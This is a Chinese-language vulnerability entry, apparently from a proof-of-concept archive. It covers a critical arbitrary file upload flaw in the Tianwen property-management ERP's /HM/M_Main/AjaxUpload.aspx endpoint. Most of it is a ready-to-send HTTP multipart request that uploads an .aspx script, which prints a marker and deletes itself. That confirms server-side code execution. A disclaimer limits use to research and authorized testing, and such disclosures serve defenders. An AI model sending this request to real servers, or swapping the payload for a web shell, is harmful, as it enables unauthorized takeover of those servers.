---
title: 天问物业ERP系统 /HM/M_Main/AjaxUpload.aspx 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 天问
product: 天问物业ERP系统
published: '2026-04-24'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/x7whpkZ9ErOetdY3IyaXCbpK-WJPTpkBYfTaZ7hs3i_69roSG-qWYm86UbT6cfOseIEQL2HflEvTUHJoeOmWOsTFhRApmjF1xOgkB9C39lI8hOYm_k75O-0VY10OhA
references:
- https://www.ddpoc.com/DVB-2023-5717.html
- https://cn-sec.com/archives/3307573.html
- https://www.ddpoc.com/DVB-2023-4274.html
- https://github.com/eeeeeeeeee-code/POC
- https://cn-sec.com/archives/3086020.html
---

# 天问物业ERP系统 /HM/M_Main/AjaxUpload.aspx 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x7whpkZ9ErOetdY3IyaXCbpK-WJPTpkBYfTaZ7hs3i_69roSG-qWYm86UbT6cfOseIEQL2HflEvTUHJoeOmWOsTFhRApmjF1xOgkB9C39lI8hOYm_k75O-0VY10OhA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：天问物业ERP系统
- **收录日期**：2026-04-24
- **PoC 状态**：Public

## 描述

天问物业管理系统是一款面向物业管理企业的综合管理平台，提供房产管理、客户管理、收费管理、设备管理、合同管理等核心功能模块，广泛应用于住宅小区、商业综合体、写字楼等各类物业管理场景。天问物业 /HM/M_Main/AjaxUpload.aspx 接口存在文件上传漏洞，攻击者可上传恶意文件获取服务器权限。

## PoC

```http
POST /HM/M_Main/AjaxUpload.aspx HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36
Content-Length: 302
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarySwvD8hSn3Z0sHfMu
Cookie: JSESSIONID=0000dBqbBaKUSFPmzZyzIVvGfj2:ncMem07
Accept-Encoding: gzip

------WebKitFormBoundarySwvD8hSn3Z0sHfMu
Content-Disposition: form-data; name="UpFileData"; filename="ybdpqoee.aspx"


<%@ Page Language="C#"%><% Response.Write("ryiymufqfeklbyokdmbj");System.IO.File.Delete(Server.MapPath(Request.Url.AbsolutePath)); %>
------WebKitFormBoundarySwvD8hSn3Z0sHfMu--
```

独立文件：[`pocs/2026/2026_天问物业erp系统-hm-m-main-ajaxupload-aspx-文件上传漏洞.http`](../../pocs/2026/2026_天问物业erp系统-hm-m-main-ajaxupload-aspx-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.ddpoc.com/DVB-2023-5717.html
- https://cn-sec.com/archives/3307573.html
- https://www.ddpoc.com/DVB-2023-4274.html
- https://github.com/eeeeeeeeee-code/POC
- https://cn-sec.com/archives/3086020.html
